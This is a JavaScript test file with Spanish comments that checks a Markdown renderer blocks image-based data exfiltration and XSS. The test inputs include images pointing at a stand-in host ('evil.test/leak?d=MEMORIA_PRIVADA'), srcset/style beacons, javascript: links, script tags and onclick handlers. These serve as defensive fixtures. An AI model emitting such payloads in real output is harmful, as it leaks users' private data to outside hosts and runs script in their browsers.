// F88 — política de renderizado. Ejecutar: node --test test/markdown.test.mjs
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { JSDOM } from 'jsdom'

const dom = new JSDOM('<!doctype html><html><body></body></html>')
globalThis.window = dom.window
globalThis.document = dom.window.document
const { renderMarkdown } = await import('../src/services/markdown.js')

const render = (md) => renderMarkdown(md)

test('imagen remota con datos en la consulta se bloquea', () => {
  const h = render('![x](https://evil.test/leak?d=MEMORIA_PRIVADA)')
  assert.ok(!/<img/i.test(h), h)
  assert.ok(!h.includes('evil.test/leak?d='), 'la URL con datos no debe quedar en el DOM')
  assert.ok(h.includes('img-bloqueada'))
})
test('imagen con URL relativa al protocolo se bloquea', () => {
  const h = render('![x](//evil.test/a.png)')
  assert.ok(!/<img/i.test(h), h)
})
test('<img> HTML crudo se bloquea', () => {
  const h = render('hola <img src="https://evil.test/p.gif?d=SECRETO"> adiós')
  assert.ok(!/<img/i.test(h), h)
  assert.ok(!h.includes('SECRETO'))
})
test('svg en data: se bloquea', () => {
  const h = render('![x](data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=)')
  assert.ok(!/<img/i.test(h), h)
})
test('srcset y style no sobreviven', () => {
  const h = render('<img src="/api/files/raw?path=a.png" srcset="https://evil.test/x 2x" style="background:url(https://evil.test)">')
  assert.ok(!h.includes('srcset') && !h.includes('style') && !h.includes('evil.test'), h)
})
test('png en data: base64 y ruta /api/ se permiten', () => {
  const a = render('![ok](data:image/png;base64,iVBORw0KGgo=)')
  const b = render('![ok](/api/files/raw?path=abc.png)')
  assert.ok(/<img[^>]+src="data:image\/png;base64,/.test(a), a)
  assert.ok(/<img[^>]+src="\/api\/files/.test(b), b)
})
test('enlaces: rel, target y title con la URL completa', () => {
  const h = render('[web](https://example.org/a?b=1)')
  assert.ok(h.includes('rel="noopener noreferrer nofollow"'))
  assert.ok(h.includes('target="_blank"'))
  assert.ok(h.includes('title="https://example.org/a?b=1"'))
})
test('enlace javascript: y data: pierden el href', () => {
  for (const u of ['javascript:alert(1)', 'data:image/png;base64,AAAA', 'vbscript:x']) {
    const h = render(`[x](${u})`)
    assert.ok(!/href=/.test(h), `${u} -> ${h}`)
  }
})
test('etiquetas activas y eventos desaparecen', () => {
  const h = render('<script>alert(1)</script><iframe src="x"></iframe><a href="#" onclick="x()">a</a>')
  assert.ok(!/<script|<iframe|onclick/i.test(h), h)
})
test('el Markdown normal sigue funcionando', () => {
  const h = render('# Título\n\n- uno\n- dos\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n`código`')
  for (const t of ['<h1', '<ul', '<li', '<table', '<code']) assert.ok(h.includes(t), t)
})

// F68 — `marked` 12 → 18: una muestra representativa sigue produciendo la misma estructura y el sanitizado sigue activo.
test('muestra completa: título, lista, tabla, código, enlace y script', () => {
  const h = render('# Título\n\nlínea 1\nlínea 2\n\n- uno\n- dos\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n```js\nconst x = 1\n```\n\n[web](https://example.com)\n\n<script>alert(1)</script>')
  assert.match(h, /<h1[^>]*>Título<\/h1>/)
  assert.match(h, /línea 1<br\s*\/?>\s*línea 2/)            // breaks: true
  assert.match(h, /<ul>[\s\S]*<li>uno<\/li>[\s\S]*<li>dos<\/li>/)
  assert.match(h, /<table>[\s\S]*<th[^>]*>a<\/th>[\s\S]*<td[^>]*>2<\/td>/)
  assert.match(h, /<pre><code[^>]*>[\s\S]*const[\s\S]*x/)
  assert.match(h, /<a [^>]*href="https:\/\/example\.com"/)
  assert.ok(!/<script/i.test(h), 'el script debe quedar eliminado por DOMPurify')
})
